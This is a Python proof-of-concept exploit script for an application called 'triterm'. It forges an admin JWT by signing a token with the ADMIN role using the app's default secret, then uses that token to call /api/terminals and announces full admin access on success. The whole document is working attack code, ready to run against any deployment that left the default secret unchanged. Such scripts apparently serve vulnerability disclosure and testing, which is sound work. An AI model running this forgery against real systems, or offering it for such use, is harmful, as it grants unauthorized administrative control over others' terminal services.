#!/usr/bin/env python3
"""
triterm — Admin JWT Token Forgery via Default JWT_SECRET
Usage: python3 forge_jwt.py <base_url> [jwt_secret]
Example: python3 forge_jwt.py http://localhost:3000
"""
import sys, json, time, base64
import requests

try:
    import jwt
except ImportError:
    print("[-] Install PyJWT: pip install PyJWT")
    sys.exit(1)

DEFAULT_SECRET = "your-secret-key-change-in-production"

def forge_token(secret: str) -> str:
    payload = {
        "userId": "00000000-0000-0000-0000-000000000001",
        "email": "admin@pwned.local",
        "username": "pwned-admin",
        "role": "ADMIN",
        "iat": int(time.time()),
        "exp": int(time.time()) + 86400,
    }
    return jwt.encode(payload, secret, algorithm="HS256")

if __name__ == "__main__":
    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:3000"
    secret = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_SECRET

    print(f"[*] Forging admin JWT with secret: {secret!r}")
    token = forge_token(secret)
    print(f"[+] Token: {token}")

    # Test against the API
    r = requests.get(f"{base}/api/terminals",
                     headers={"Authorization": f"Bearer {token}"})
    print(f"[+] GET /api/terminals → HTTP {r.status_code}")
    if r.status_code == 200:
        print("[+] JWT FORGERY SUCCESSFUL — full admin access")
        print(json.dumps(r.json(), indent=2)[:500])
    else:
        print(f"[-] Response: {r.text[:200]}")
